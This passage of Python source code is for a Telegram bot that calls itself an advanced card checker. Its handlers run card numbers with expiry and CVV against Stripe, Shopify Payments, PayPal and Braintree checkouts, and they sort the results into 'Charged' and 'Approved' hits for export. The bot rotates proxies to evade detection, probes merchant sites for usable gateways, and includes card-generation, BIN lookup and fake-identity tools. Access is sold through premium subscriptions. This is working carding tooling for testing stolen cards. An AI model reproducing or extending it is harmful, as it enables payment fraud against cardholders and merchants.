        f"━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"📊 𝐓𝐨𝐭𝐚𝐥: {total}\n"
        f"💎 𝐂𝐡𝐚𝐫𝐠𝐞𝐝: {len(charged_list)}\n"
        f"✅ 𝐀𝐩𝐩𝐫𝐨𝐯𝐞𝐝: {len(approved_list)}\n"
        f"❌ 𝐃𝐞𝐜𝐥𝐢𝐧𝐞𝐝: {len(declined_list)}\n"
        f"⚠️ 𝐄𝐫𝐫𝐨𝐫𝐬: {len(errors_list)}\n"
        f"⚡ 𝐖𝐨𝐫𝐤𝐞𝐫𝐬: {worker_count}\n"
        f"⏱️ 𝐓𝐨𝐨𝐤: {took:.1f}𝐬"
    )
    buttons_final = [
        [Button.inline(f"💎 𝗖𝗵𝗮𝗿𝗴𝗲𝗱 {len(charged_list)}",
                       f"export_charged:{user_id}".encode(), style="success")],
        [Button.inline(f"✅ 𝗔𝗽𝗽𝗿𝗼𝘃𝗲𝗱 {len(approved_list)}",
                       f"export_approved:{user_id}".encode(), style="primary")],
        [Button.inline(f"⚠️ 𝗘𝗿𝗿𝗼𝗿𝘀 {len(errors_list)}",
                       f"export_errors:{user_id}".encode(), style="danger")],
    ]
    try:
        await msg.edit(final_text, buttons=buttons_final, parse_mode='html')
    except Exception:
        try:
            await bot.send_message(user_id, final_text, buttons=buttons_final, parse_mode='html')
        except Exception:
            pass

    hits = charged_list + approved_list
    if hits:
        fname = f"shopify_hits_{user_id}.txt"
        with open(fname, 'w') as f:
            for r in hits:
                f.write(f"{r['card']}\n")
        try:
            await bot.send_file(user_id, fname, caption=premium_emoji(
                f"💎 <b>𝐇𝐢𝐭𝐬</b> ({len(hits)})"
            ), parse_mode='html')
        except Exception:
            pass
        try:
            os.remove(fname)
        except Exception:
            pass


async def _send_shopify_hit(user_id, result, user_display="Unknown"):
    try:
        card = result.get('card')
        if not isinstance(card, str) or '|' not in card:
            logger.warning(f"[_send_shopify_hit] invalid card: {card!r}")
            return

        st   = result.get('status', 'Error')
        resp = escape((result.get('message') or '')[:60])
        info = _secret_bin_info(card.split('|')[0]) or {}

        bin_line     = f"{info.get('brand','-')} - {info.get('type','-')} - {info.get('level','-')}"
        bank_line    = f"{info.get('bank','-')} - {info.get('flag','🏳️')}"
        country_line = f"{info.get('country','-')} [ {info.get('flag','🏳️')} ]"

        header = "𝐂𝐡𝐚𝐫𝐠𝐞𝐝 💎" if st == 'Charged' else "𝐀𝐩𝐩𝐫𝐨𝐯𝐞𝐝 ✅"

        text = (
            f"<b>{header}</b>\n\n"
            f"<b>💳 𝗖𝗖</b> ⇾ <code>{escape(card)}</code>\n"
            f"<b>🔍 𝗥𝗲𝘀𝗽𝗼𝗻𝘀𝗲</b> ⇾ <code>{resp}</code>\n"
            f"<b>🛑 𝗚𝗮𝘁𝗲𝘄𝗮𝘆</b> ⇾ Shopify Payments\n"          # أُضيف \n
            f"<b>💸 𝗣𝗿𝗶𝗰𝗲</b> ⇾ {result.get('price','$0.00')}\n\n"
            f"<b>🧹 𝐁𝐢𝐧</b> ➜ {bin_line}\n"
            f"<b>💬 𝐁𝐚𝐧𝐤</b> ➜ {bank_line}\n"
            f"<b>🌍 𝐂𝗼𝘂𝗻𝘁𝗿𝘆</b> ➜ {country_line}\n"              # أُضيف \n
            f"<b> 🔑 𝗥𝗲𝗾 𝗕𝘆 :</b> ➪ {escape(str(user_display))}"
        )
        await bot.send_message(user_id, premium_emoji(text), parse_mode='html')

    except Exception as e:
        logger.error(f"[_send_shopify_hit] {type(e).__name__}: {e}", exc_info=True)                           
                                                    
# ═══════════════════════════════════════════════════════════════
#              🎯 CALLBACK HANDLER
# ═══════════════════════════════════════════════════════════════

@bot.on(events.CallbackQuery)
async def callback_handler(event):
    user_id = event.sender_id
    data = event.data.decode()
    if is_banned(user_id):
        await event.answer("🚫 𝐁𝐀𝐍𝐍𝐄𝐃!", alert=True)
        return

    if data == "noop":
        await event.answer()
        return

    if data == "shopify_stop":
        if user_id in SHOPIFY_ACTIVE:
            SHOPIFY_ACTIVE[user_id]['stop'] = True
            await event.answer("🛑 𝐒𝐭𝐨𝐩𝐩𝐢𝐧𝐠...", alert=True)
        else:
            await event.answer("❌ 𝐍𝐨 𝐀𝐜𝐭𝐢𝐯𝐞 𝐒𝐜𝐚𝐧", alert=True)
        return

    if data == "stop_scan":
        if user_id in ACTIVE_MST:
            ACTIVE_MST[user_id]['stop'] = True
            await event.answer("🛑 𝐒𝐭𝐨𝐩𝐩𝐢𝐧𝐠...", alert=True)
        else:
            await event.answer("❌ 𝐍𝐨 𝐀𝐜𝐭𝐢𝐯𝐞 𝐒𝐜𝐚𝐧", alert=True)
        return

    if data == "menu_main":
        try:
            await event.delete()
        except Exception:
            pass
        text = f"""👋 <b>𝐁𝐨𝐭 𝐒𝐭𝐚𝐭𝐮𝐬: 𝐀𝐜𝐭𝐢𝐯𝐞</b> 👋
━━━━━━━━━━━━━━━━━━━━━━━━
🔥 <b>Bot BlaCk</b> 𝐢𝐬 𝐚𝐧 𝐚𝐝𝐯𝐚𝐧𝐜𝐞𝐝 𝐜𝐚𝐫𝐝 𝐜𝐡𝐞𝐜𝐤𝐞𝐫 🔥

👤 <b>𝐎𝐰𝐧𝐞𝐫</b> :> 💎 <a href="{SUPPORT_LINK}"><b>𝐁𝐥𝐚𝐂𝐤</b></a> 💎"""
        await send_start_message(user_id, premium_emoji(text), main_menu_kb(user_id))
        await event.answer()
        return

    # ═══ WORKERS ═══
    if data == "admin_workers":
        if user_id not in ADMIN_ID:
            await event.answer("❌ Admin Only!", alert=True)
            return
        await smart_edit(event, workers_text(), workers_kb())
        await event.answer()
        return

    if data.startswith("workers_inc:"):
        if user_id not in ADMIN_ID:
            await event.answer("❌ Admin Only!", alert=True)
            return
        n = int(data.split(":")[1])
        new = worker_manager.set_workers(worker_manager.get_workers() + n)
        await smart_edit(event, workers_text(), workers_kb())
        await event.answer(f"⚡ Workers: {new}", alert=True)
        return

    if data.startswith("workers_dec:"):
        if user_id not in ADMIN_ID:
            await event.answer("❌ Admin Only!", alert=True)
            return
        n = int(data.split(":")[1])
        new = worker_manager.set_workers(worker_manager.get_workers() - n)
        await smart_edit(event, workers_text(), workers_kb())
        await event.answer(f"⚡ Workers: {new}", alert=True)
        return

    if data.startswith("workers_set:"):
        if user_id not in ADMIN_ID:
            await event.answer("❌ Admin Only!", alert=True)
            return
        n = int(data.split(":")[1])
        new = worker_manager.set_workers(n)
        await smart_edit(event, workers_text(), workers_kb())
        await event.answer(f"⚡ Workers: {new}", alert=True)
        return

        

    # ═══ GATEWAYS CONTROL ═══
    if data == "admin_gateways_ctrl":
        if user_id not in ADMIN_ID:
            await event.answer("❌ Admin Only!", alert=True)
            return
        status = load_gateways_status()
        buttons = []
        for gw, active in status.items():
            icon = "🟢" if active else "🔴"
            state = "𝐎𝐧" if active else "𝐎𝐟𝐟"
            buttons.append([Button.inline(
                f"{icon} {get_gateway_display_name(gw)} [{state}]",
                f"toggle_gw:{gw}".encode(),
                style="success" if active else "danger",
                icon=5219943216781995020
            )])
        buttons.append([Button.inline("𝐁𝐚𝐜𝐤 𝐓𝐨 𝐀𝐝𝐦𝐢𝐧", b"admin_panel", icon=5445350109862720603)])
        text = "🚦 <b>𝐆𝐚𝐭𝐞𝐰𝐚𝐲𝐬 𝐂𝐨𝐧𝐭𝐫𝐨𝐥</b>\n\n𝐂𝐥𝐢𝐜𝐤 𝐭𝐨 𝐭𝐨𝐠𝐠𝐥𝐞:"
        await smart_edit(event, premium_emoji(text), buttons)
        await event.answer()
        return

    if data.startswith("toggle_gw:"):
        if user_id not in ADMIN_ID:
            await event.answer("❌ Admin Only!", alert=True)
            return
        gw = data.split(":", 1)[1]
        new_state = toggle_gateway(gw)
        status = load_gateways_status()
        buttons = []
        for g, active in status.items():
            icon = "🟢" if active else "🔴"
            state = "𝐎𝐧" if active else "𝐎𝐟𝐟"
            buttons.append([Button.inline(
                f"{icon} {get_gateway_display_name(g)} [{state}]",
                f"toggle_gw:{g}".encode(),
                style="success" if active else "danger",
                icon=5219943216781995020
            )])
        buttons.append([Button.inline("𝐁𝐚𝐜𝐤 𝐓𝐨 𝐀𝐝𝐦𝐢𝐧", b"admin_panel", icon=5445350109862720603)])
        try:
            await event.edit(
                premium_emoji("🚦 <b>𝐆𝐚𝐭𝐞𝐰𝐚𝐲𝐬 𝐂𝐨𝐧𝐭𝐫𝐨𝐥</b>\n\n𝐂𝐥𝐢𝐜𝐤 𝐭𝐨 𝐭𝐨𝐠𝐠𝐥𝐞:"),
                buttons=buttons, parse_mode='html'
            )
        except Exception:
            pass
        state_txt = "🟢 𝐀𝐜𝐭𝐢𝐯𝐚𝐭𝐞𝐝" if new_state else "🔴 𝐒𝐭𝐨𝐩𝐩𝐞𝐝"
        await event.answer(f"{state_txt}: {get_gateway_display_name(gw)}", alert=True)
        return

    # ═══ GATEWAYS MENU ═══
    if data == "getaways_kb":
        text = """🔱 <b>𝐆𝐚𝐭𝐞𝐰𝐚𝐲𝐬</b>

⚡ 𝐀𝐯𝐚𝐢𝐥𝐚𝐛𝐥𝐞:
🌟 Stripe Auth
🛑 Shopify Payments
🔘 Braintree VBV

👇 𝐒𝐞𝐥𝐞𝐜𝐭:"""
        await smart_edit(event, premium_emoji(text), gateways_kb())
        await event.answer()
        return

    if data == "gw_checker":
        if not is_gateway_active("stripe"):
            await event.answer("🛠️ 𝐓𝐡𝐢𝐬 𝐠𝐚𝐭𝐞𝐰𝐚𝐲 𝐢𝐬 𝐮𝐧𝐝𝐞𝐫 𝐦𝐚𝐢𝐧𝐭𝐞𝐧𝐚𝐧𝐜𝐞!", alert=True)
            return
        text = """💎 <b>𝐂𝐚𝐫𝐝 𝐂𝐡𝐞𝐜𝐤𝐞𝐫</b>
━━━━━━━━━━━━━━━━━━━━━━━━
📝 <b>𝐔𝐬𝐚𝐠𝐞:</b>
├─ <code>/st1 CC|MM|YY|CVV</code>
└─ <code>/mst</code> (reply to .txt)
━━━━━━━━━━━━━━━━━━━━━━━━"""
        await smart_edit(event, premium_emoji(text), checker_kb())
        await event.answer()
        return

    if data == "gw_paypal":
        if not is_gateway_active("paypal"):
            await event.answer("🛠️ 𝐓𝐡𝐢𝐬 𝐠𝐚𝐭𝐞𝐰𝐚𝐲 𝐢𝐬 𝐮𝐧𝐝𝐞𝐫 𝐦𝐚𝐢𝐧𝐭𝐞𝐧𝐚𝐧𝐜𝐞!", alert=True)
            return
        text = """💳 <b>𝐏𝐚𝐲𝐏𝐚𝐥 𝐂𝐡𝐞𝐜𝐤𝐞𝐫</b>
━━━━━━━━━━━━━━━━━━━━━━━━
📝 <b>𝐔𝐬𝐚𝐠𝐞:</b>
├─ <code>/pp CC|MM|YY|CVV</code>
└─ <code>/mpp</code> (reply to .txt)

💰 <b>𝐏𝐫𝐢𝐜𝐞:</b> £5.80 (fixed)
━━━━━━━━━━━━━━━━━━━━━━━━"""
        await smart_edit(event, premium_emoji(text), paypal_kb())
        await event.answer()
        return

    if data == "gw_help_pp":
        await event.answer("💳 /pp CC|MM|YY|CVV", alert=True); return
    if data == "gw_help_mpp":
        await event.answer("📂 Reply to .txt with /mpp", alert=True); return



    if data == "gw_shopify":
        if not is_gateway_active("shopify"):
            await event.answer("🛠️ 𝐓𝐡𝐢𝐬 𝐠𝐚𝐭𝐞𝐰𝐚𝐲 𝐢𝐬 𝐮𝐧𝐝𝐞𝐫 𝐦𝐚𝐢𝐧𝐭𝐞𝐧𝐚𝐧𝐜𝐞!", alert=True)
            return
        text = """🛍️ <b>𝐒𝐡𝐨𝐩𝐢𝐟𝐲 𝐏𝐚𝐲𝐦𝐞𝐧𝐭𝐬</b>
━━━━━━━━━━━━━━━━━━━━━━━━
🔌 𝐑𝐞𝐪𝐮𝐢𝐫𝐞𝐬: 𝐏𝐫𝐨𝐱𝐢𝐞𝐬

📝 <b>𝐂𝐨𝐦𝐦𝐚𝐧𝐝𝐬:</b>
├─ <code>/sh CC|MM|YY|CVV</code>
├─ <code>/msh</code> (reply to .txt)
└─ <code>/addproxy host:port</code>
━━━━━━━━━━━━━━━━━━━━━━━━"""
        await smart_edit(event, premium_emoji(text), shopify_kb())
        await event.answer()
        return

    if data == "gw_braintree":
        if not is_gateway_active("braintree"):
            await event.answer("🛠️ 𝐓𝐡𝐢𝐬 𝐠𝐚𝐭𝐞𝐰𝐚𝐲 𝐢𝐬 𝐮𝐧𝐝𝐞𝐫 𝐦𝐚𝐢𝐧𝐭𝐞𝐧𝐚𝐧𝐜𝐞!", alert=True)
            return
        text = """🏦 <b>𝐁𝐫𝐚𝐢𝐧𝐭𝐫𝐞𝐞 𝟑𝐃𝐒𝟐 𝐂𝐡𝐞𝐜𝐤𝐞𝐫</b>
━━━━━━━━━━━━━━━━━━━━━━━━
📝 <b>𝐔𝐬𝐚𝐠𝐞:</b>
└─ <code>/b3 CC|MM|YY|CVV</code>

📊 <b>𝐒𝐭𝐚𝐭𝐮𝐬:</b>
├─ ✅ 𝐏𝐀𝐒𝐒𝐄𝐃 — 𝐀𝐩𝐩𝐫𝐨𝐯𝐞𝐝
└─ 🔐 𝐎𝐓𝐏 — 𝐂𝐡𝐚𝐥𝐥𝐞𝐧𝐠𝐞
━━━━━━━━━━━━━━━━━━━━━━━━"""
        await smart_edit(event, premium_emoji(text), braintree_kb())
        await event.answer()
        return

    if data == "gw_help_sh":
        await event.answer("🛍️ /sh CC|MM|YY|CVV", alert=True); return
    if data == "gw_help_msh":
        await event.answer("📂 Reply to .txt with /msh", alert=True); return
    if data == "gw_help_chk":
        await event.answer("📂 Reply to .txt with /chk", alert=True); return
    if data == "gw_help_addproxy":
        await event.answer("🔌 /addproxy host:port:user:pass", alert=True); return
    if data == "gw_help_st1":
        await event.answer("📝 /st1 CC|MM|YY|CVV", alert=True); return
    if data == "gw_help_mst":
        await event.answer("📂 Reply to .txt with /mst", alert=True); return
    if data == "gw_help_b3":
        await event.answer("🏦 /b3 CC|MM|YY|CVV", alert=True); return

    # ═══ TOOLS ═══
    if data == "menu_tools":
        text = "⚡ <b>𝐓𝐨𝐨𝐥𝐬 𝐌𝐞𝐧𝐮</b>"
        await smart_edit(event, premium_emoji(text), tools_kb())
        await event.answer()
        return

    if data == "tool_ccgen":
        await event.answer("💳 /gen 411111 10", alert=True); return
    if data == "tool_binsearch":
        await event.answer("🔍 /search 411111", alert=True); return
    if data == "tool_fake":
        await event.answer("🎭 /fake eg", alert=True); return
    if data == "tool_split":
        await event.answer("📂 /split 500", alert=True); return
    if data == "tool_clean":
        await event.answer("🧹 /clean", alert=True); return
    if data == "tool_binlookup":
        await event.answer("🔎 /bin 411111", alert=True); return
    if data == "tool_filter":
        await event.answer("🎯 /filter", alert=True); return
    if data == "tool_proxies":
        proxies = get_user_proxies(user_id)
        await event.answer(f"🔌 {len(proxies)} proxies\n/addproxy", alert=True); return

    # ═══ BUY ═══
    if data == "buy_subscription":
        if is_premium(user_id):
            await event.answer("✅ Already Premium!", alert=True); return
        text = """⭐ <b>𝐏𝐥𝐚𝐧𝐬</b>

• 1 Hour — 15 ⭐
• 1 Day — 50 ⭐
• 1 Week — 250 ⭐
• 1 Month — 800 ⭐"""
        await smart_edit(event, premium_emoji(text), buy_kb())
        await event.answer()
        return

    if data.startswith("buy_plan_"):
        plan = data.replace("buy_plan_", "")
        if plan not in STARS_PLANS:
            await event.answer("❌ Invalid plan!", alert=True); return
        p = STARS_PLANS[plan]
        try:
            await bot.send_invoice(
                user_id,
                title=f"Premium - {p['title']}",
                description=f"Unlock premium for {p['title']}",
                payload=f"premium_stars:{plan}",
                provider="",
                currency="XTR",
                prices=[types.LabeledPrice(label=p['title'], amount=p['stars'])],
            )
            await event.answer("💳 Invoice sent!", alert=True)
        except Exception as e:
            logger.error(f"[buy_plan] {e}")
            await event.answer(f"❌ Error: {str(e)[:60]}", alert=True)
        return

    # ═══ ACCOUNT ═══
    if data == "account_info":
        info = {
            'id': user_id,
            'subscription': '👑 Premium' if is_premium(user_id) else '🆓 Free',
            'expiry': 'Lifetime' if user_id in ADMIN_ID else 'N/A',
            'per_file_limit': get_user_limits(user_id)['per_file'],
            'daily_limit': get_user_limits(user_id)['per_day'],
            'daily_used': get_daily_used(user_id),
        }
        text = f"""👤 <b>𝐀𝐜𝐜𝐨𝐮𝐧𝐭</b>
🛒 𝐈𝐃: <code>{info['id']}</code>
💎 𝐒𝐮𝐛: {info['subscription']}
⏳ 𝐄𝐱𝐩𝐢𝐫𝐲: {info['expiry']}
📁 𝐏𝐞𝐫 𝐅𝐢𝐥𝐞: {info['per_file_limit']}
📁 𝐏𝐞𝐫 𝐃𝐚𝐲: {info['daily_limit']}
⚡ 𝐔𝐬𝐞𝐝: {info['daily_used']}"""
        await smart_edit(event, premium_emoji(text), account_kb())
        await event.answer()
        return

    # ═══ ADMIN ═══
    if data == "admin_panel":
        if user_id not in ADMIN_ID:
            await event.answer("❌ Admin Only!", alert=True); return
        text = "⚙️ <b>𝐀𝐝𝐦𝐢𝐧 𝐏𝐚𝐧𝐞𝐥</b>"
        await smart_edit(event, premium_emoji(text), admin_panel_kb())
        await event.answer()
        return

    if data == "admin_active_scans":
        if user_id not in ADMIN_ID:
            await event.answer("❌ Admin Only!", alert=True); return
        scans = get_active_scans()
        if not scans:
            text = "📭 <b>𝐍𝐨 𝐀𝐜𝐭𝐢𝐯𝐞 𝐒𝐜𝐚𝐧𝐬</b>"
        else:
            text = f"⚡ <b>{len(scans)} 𝐀𝐜𝐭𝐢𝐯𝐞 𝐒𝐜𝐚𝐧𝐬</b>\n"
            for s in scans[:10]:
                text += f"<code>{s['scan_id']}</code> — {s['type']}\n"
        await smart_edit(event, premium_emoji(text), admin_back_kb())
        await event.answer()
        return

    if data == "admin_premium_list":
        if user_id not in ADMIN_ID:
            await event.answer("❌ Admin Only!", alert=True); return
        premium = load_json(PREMIUM_FILE)
        text = f"👑 <b>𝐏𝐫𝐞𝐦𝐢𝐮𝐦 ({len(premium)})</b>\n"
        for uid in list(premium.keys())[:20]:
            text += f"• <code>{uid}</code>\n"
        await smart_edit(event, premium_emoji(text), admin_back_kb())
        await event.answer()
        return

    if data == "admin_stats_btn":
        if user_id not in ADMIN_ID:
            await event.answer("❌ Admin Only!", alert=True); return
        users = load_json(USERS_FILE)
        premium = load_json(PREMIUM_FILE)
        text = f"📊 <b>𝐒𝐭𝐚𝐭𝐬</b>\n👤 Users: {len(users)}\n👑 Premium: {len(premium)}"
        await smart_edit(event, premium_emoji(text), admin_back_kb())
        await event.answer()
        return

    if data == "admin_key_manager":
        if user_id not in ADMIN_ID:
            await event.answer("❌ Admin Only!", alert=True); return
        text = "🔑 <b>𝐊𝐞𝐲𝐬</b>\n\n<code>/genkeys AMT HOURS LIMIT</code>"
        await smart_edit(event, premium_emoji(text), admin_back_kb())
        await event.answer()
        return

    if data == "admin_user_manager":
        if user_id not in ADMIN_ID:
            await event.answer("❌ Admin Only!", alert=True); return
        text = "👤 <b>𝐔𝐬𝐞𝐫𝐬</b>\n\n<code>/addpremium USER_ID HOURS</code>"
        await smart_edit(event, premium_emoji(text), admin_back_kb())
        await event.answer()
        return

    if data == "admin_limits_manager":
        if user_id not in ADMIN_ID:
            await event.answer("❌ Admin Only!", alert=True); return
        limits = load_limits()
        text = f"📊 <b>𝐋𝐢𝐦𝐢𝐭𝐬</b>\n\nFree: {limits['free_per_file']}/{limits['free_per_day']}\nPremium: {limits['premium_per_file']}/{limits['premium_per_day']}"
        await smart_edit(event, premium_emoji(text), admin_back_kb())
        await event.answer()
        return

    if data == "admin_ban":
        if user_id not in ADMIN_ID:
            await event.answer("❌ Admin Only!", alert=True); return
        await smart_edit(event, premium_emoji("🚫 <code>/ban USER_ID</code>"), admin_back_kb())
        await event.answer()
        return

    if data == "admin_unban":
        if user_id not in ADMIN_ID:
            await event.answer("❌ Admin Only!", alert=True); return
        await smart_edit(event, premium_emoji("🔓 <code>/unban USER_ID</code>"), admin_back_kb())
        await event.answer()
        return

    # ═══ EXPORT ═══
    if data.startswith("export_charged:"):
        target = int(data.split(":")[1])
        if user_id != target:
            await event.answer("❌ Not yours!", alert=True); return
        results = SHOPIFY_SESSION_RESULTS.get(user_id, {})
        charged = results.get('charged', [])
        if not charged:
            await event.answer("❌ No charged", alert=True); return
        fname = f"charged_{user_id}.txt"
        with open(fname, 'w') as f:
            for r in charged:
                f.write(f"{r.get('card', r)}\n")
        await bot.send_file(user_id, fname, caption=premium_emoji(f"💎 {len(charged)}"), parse_mode='html')
        os.remove(fname)
        await event.answer("✅ Sent!")
        return

    if data.startswith("export_approved:"):
        target = int(data.split(":")[1])
        if user_id != target:
            await event.answer("❌ Not yours!", alert=True); return
        results = SHOPIFY_SESSION_RESULTS.get(user_id, {})
        approved = results.get('approved', [])
        if not approved:
            await event.answer("❌ No approved", alert=True); return
        fname = f"approved_{user_id}.txt"
        with open(fname, 'w') as f:
            for r in approved:
                f.write(f"{r.get('card', r)}\n")
        await bot.send_file(user_id, fname, caption=premium_emoji(f"✅ {len(approved)}"), parse_mode='html')
        os.remove(fname)
        await event.answer("✅ Sent!")
        return

    if data.startswith("export_errors:"):
        target = int(data.split(":")[1])
        if user_id != target:
            await event.answer("❌ Not yours!", alert=True); return
        results = SHOPIFY_SESSION_RESULTS.get(user_id, {})
        errors = results.get('errors', [])
        if not errors:
            await event.answer("❌ No errors", alert=True); return
        fname = f"errors_{user_id}.txt"
        with open(fname, 'w') as f:
            for r in errors:
                if isinstance(r, dict):
                    f.write(f"{r.get('card', '?')} | {r.get('message', '?')}\n")
                else:
                    f.write(f"{r}\n")
        await bot.send_file(user_id, fname, caption=premium_emoji(f"⚠️ {len(errors)}"), parse_mode='html')
        os.remove(fname)
        await event.answer("✅ Sent!")
        return

    if data.startswith("user_stop_scan:"):
        target = int(data.split(":")[1])
        if user_id != target and user_id not in ADMIN_ID:
            await event.answer("❌ Not yours!", alert=True); return
        if target in ACTIVE_SCANS:
            ACTIVE_SCANS[target]['stop_flag'] = True
            await event.answer("🛑 Stopping...", alert=True)
        else:
            await event.answer("❌ No scan", alert=True)
        return


# ═══════════════════════════════════════════════════════════════
#              🔌 PROXY COMMANDS
# ═══════════════════════════════════════════════════════════════

@bot.on(events.NewMessage(pattern='/addproxy'))
async def addproxy_cmd(event):
    user_id = event.sender_id
    if is_banned(user_id):
        return

    raw = None
    if event.reply_to_msg_id:
        reply = await event.get_reply_message()
        if reply and reply.text:
            raw = reply.text.strip()
        elif reply and reply.file and reply.file.name.endswith('.txt'):
            try:
                fp = await reply.download_media()
                async with aiofiles.open(fp, 'r', encoding='utf-8', errors='ignore') as f:
                    raw = await f.read()
                os.remove(fp)
            except Exception:
                pass
    if not raw:
        parts = event.raw_text.split('\n')
        if len(parts) >= 2:
            raw = '\n'.join(parts[1:])

    if not raw:
        await event.reply(premium_emoji(
            "📝 <b>𝐔𝐬𝐚𝐠𝐞:</b>\n"
            "<code>/addproxy\nhost:port:user:pass</code>\n"
            "أو رد على ملف .txt"
        ), parse_mode='html')
        return

    proxies_to_add = []
    for line in raw.splitlines():
        line = line.strip()
        if not line or line.startswith('#') or line.startswith('//'):
            continue
        if ',' in line:
            for p in line.split(','):
                p = p.strip()
                if p and not p.startswith('#'):
                    proxies_to_add.append(p)
        else:
            proxies_to_add.append(line)

    if not proxies_to_add:
        await event.reply(premium_emoji("❌ <b>𝐍𝐨 𝐏𝐫𝐨𝐱𝐢𝐞𝐬!</b>"), parse_mode='html')
        return

    proxies_to_add = list(dict.fromkeys(proxies_to_add))
    if len(proxies_to_add) > 500:
        proxies_to_add = proxies_to_add[:500]

    status_msg = await event.reply(premium_emoji(
        f"🚀 <b>𝐓𝐞𝐬𝐭𝐢𝐧𝐠 {len(proxies_to_add)} 𝐏𝐫𝐨𝐱𝐢𝐞𝐬...</b>"
    ), parse_mode='html')

    semaphore = asyncio.Semaphore(30)
    alive = []
    dead = []
    processed = [0]
    lock = asyncio.Lock()
    total = len(proxies_to_add)

    async def check_one(proxy):
        async with semaphore:
            result = await test_proxy(proxy, timeout_per_url=10)
            async with lock:
                processed[0] += 1
                if result['status'] == 'alive':
                    alive.append(proxy)
                    add_user_proxy(user_id, proxy)
                else:
                    dead.append(proxy)
                if processed[0] % 5 == 0 or processed[0] == total:
                    try:
                        await bot.edit_message(user_id, status_msg.id, premium_emoji(
                            f"🔄 <b>[{processed[0]}/{total}]</b>\n✅ {len(alive)} | ❌ {len(dead)}"
                        ), parse_mode='html')
                    except Exception:
                        pass

    await asyncio.gather(*[check_one(p) for p in proxies_to_add], return_exceptions=True)

    total_user = get_user_proxy_count(user_id)
    await bot.edit_message(user_id, status_msg.id, premium_emoji(
        f"🚀 <b>𝐏𝐫𝐨𝐱𝐲 𝐂𝐡𝐞𝐜𝐤 𝐂𝐨𝐦𝐩𝐥𝐞𝐭𝐞!</b>\n"
        f"✅ 𝐀𝐥𝐢𝐯𝐞: {len(alive)}\n"
        f"❌ 𝐃𝐞𝐚𝐝: {len(dead)}\n"
        f"📠 𝐘𝐨𝐮𝐫 𝐓𝐨𝐭𝐚𝐥: {total_user}"
    ), parse_mode='html')


@bot.on(events.NewMessage(pattern='/proxy'))
async def proxy_cmd(event):
    user_id = event.sender_id
    if is_banned(user_id):
        return
    proxies = load_user_proxies(user_id)
    if not proxies:
        await event.reply(premium_emoji("❌ <b>𝐍𝐨 𝐏𝐫𝐨𝐱𝐢𝐞𝐬!</b>"), parse_mode='html')
        return
    status = await event.reply(premium_emoji(f"🔄 <b>𝐂𝐡𝐞𝐜𝐤𝐢𝐧𝐠 {len(proxies)}...</b>"), parse_mode='html')
    alive = []
    dead = []
    for i, p in enumerate(proxies, 1):
        result = await test_proxy(p, timeout_per_url=10)
        if result['status'] == 'alive':
            alive.append(p)
        else:
            dead.append(p)
        if i % 10 == 0 or i == len(proxies):
            try:
                await bot.edit_message(user_id, status.id,
                    premium_emoji(f"🔄 {i}/{len(proxies)}\n✅ {len(alive)} | ❌ {len(dead)}"), parse_mode='html')
            except Exception:
                pass
    save_user_proxies(user_id, alive)
    await event.reply(premium_emoji(
        f"✅ <b>𝐑𝐞𝐜𝐡𝐞𝐜𝐤 𝐂𝐨𝐦𝐩𝐥𝐞𝐭𝐞</b>\n✅ {len(alive)}\n❌ {len(dead)}"
    ), parse_mode='html')


@bot.on(events.NewMessage(pattern='/myproxies'))
async def myproxies_cmd(event):
    user_id = event.sender_id
    if is_banned(user_id):
        return
    proxies = load_user_proxies(user_id)
    if not proxies:
        await event.reply(premium_emoji("❌ <b>𝐍𝐨 𝐏𝐫𝐨𝐱𝐢𝐞𝐬!</b>"), parse_mode='html')
        return
    text = f"🔌 <b>𝐘𝐨𝐮𝐫 𝐏𝐫𝐨𝐱𝐢𝐞𝐬 ({len(proxies)})</b>\n"
    for i, p in enumerate(proxies[:30], 1):
        text += f"{i}. <code>{p}</code>\n"
    await event.reply(premium_emoji(text), parse_mode='html')


@bot.on(events.NewMessage(pattern='/delproxy'))
async def delproxy_cmd(event):
    user_id = event.sender_id
    if is_banned(user_id):
        return
    parts = event.raw_text.split(maxsplit=1)
    if len(parts) != 2:
        await event.reply(premium_emoji("📝 <code>/delproxy host:port</code>"), parse_mode='html')
        return
    proxy = parts[1].strip()
    if remove_user_proxy(user_id, proxy):
        await event.reply(premium_emoji("✅ <b>𝐃𝐞𝐥𝐞𝐭𝐞𝐝</b>"), parse_mode='html')
    else:
        await event.reply(premium_emoji("⚠️ <b>𝐍𝐨𝐭 𝐅𝐨𝐮𝐧𝐝</b>"), parse_mode='html')


@bot.on(events.NewMessage(pattern='/clearproxies'))
async def clearproxies_cmd(event):
    user_id = event.sender_id
    if is_banned(user_id):
        return
    count = get_user_proxy_count(user_id)
    clear_user_proxies(user_id)
    await event.reply(premium_emoji(f"✅ <b>𝐂𝐥𝐞𝐚𝐫𝐞𝐝 {count}</b>"), parse_mode='html')


# ═══════════════════════════════════════════════════════════════
#              🌐 ADMIN SITES
# ═══════════════════════════════════════════════════════════════

@bot.on(events.NewMessage(pattern='/sites'))
async def admin_sites(event):
    user_id = event.sender_id
    if user_id not in ADMIN_ID:
        return
    sites = load_sites()
    if not sites:
        await event.reply(premium_emoji("📭 <b>𝐍𝐨 𝐒𝐢𝐭𝐞𝐬!</b>"), parse_mode='html')
        return
    proxies = load_user_proxies(user_id)
    if not proxies:
        await event.reply(premium_emoji("❌ <b>𝐍𝐨 𝐏𝐫𝐨𝐱𝐢𝐞𝐬!</b>"), parse_mode='html')
        return

    status = await event.reply(premium_emoji(f"🔍 <b>𝐓𝐞𝐬𝐭𝐢𝐧𝐠 {len(sites)} 𝐒𝐢𝐭𝐞𝐬...</b>"), parse_mode='html')

    semaphore = asyncio.Semaphore(10)
    working_sites = []
    working_prices = {}
    dead_sites = []
    processed = [0]
    lock = asyncio.Lock()

    async def test_one(site):
        async with semaphore:
            proxy = random.choice(proxies)
            try:
                result = await test_site_with_price(site, proxy)
            except Exception as e:
                logger.error(f"[test_one] {site}: {e}")
                result = {'site': site, 'status': 'dead', 'price': 0.0,
                          'currency': 'USD', 'gateway': 'Unknown'}
            if not isinstance(result, dict):
                result = {'site': site, 'status': 'dead', 'price': 0.0,
                          'currency': 'USD', 'gateway': 'Unknown'}
            async with lock:
                processed[0] += 1
                if result.get('status') == 'alive':
                    working_sites.append(result.get('site', site))
                    working_prices[result.get('site', site)] = result.get('price', 0.0)
                else:
                    dead_sites.append(result.get('site', site))
                if processed[0] % 5 == 0 or processed[0] == len(sites):
                    try:
                        await bot.edit_message(user_id, status.id,
                            premium_emoji(
                                f"🔍 <b>𝐓𝐞𝐬𝐭𝐢𝐧𝐠...</b>\n"
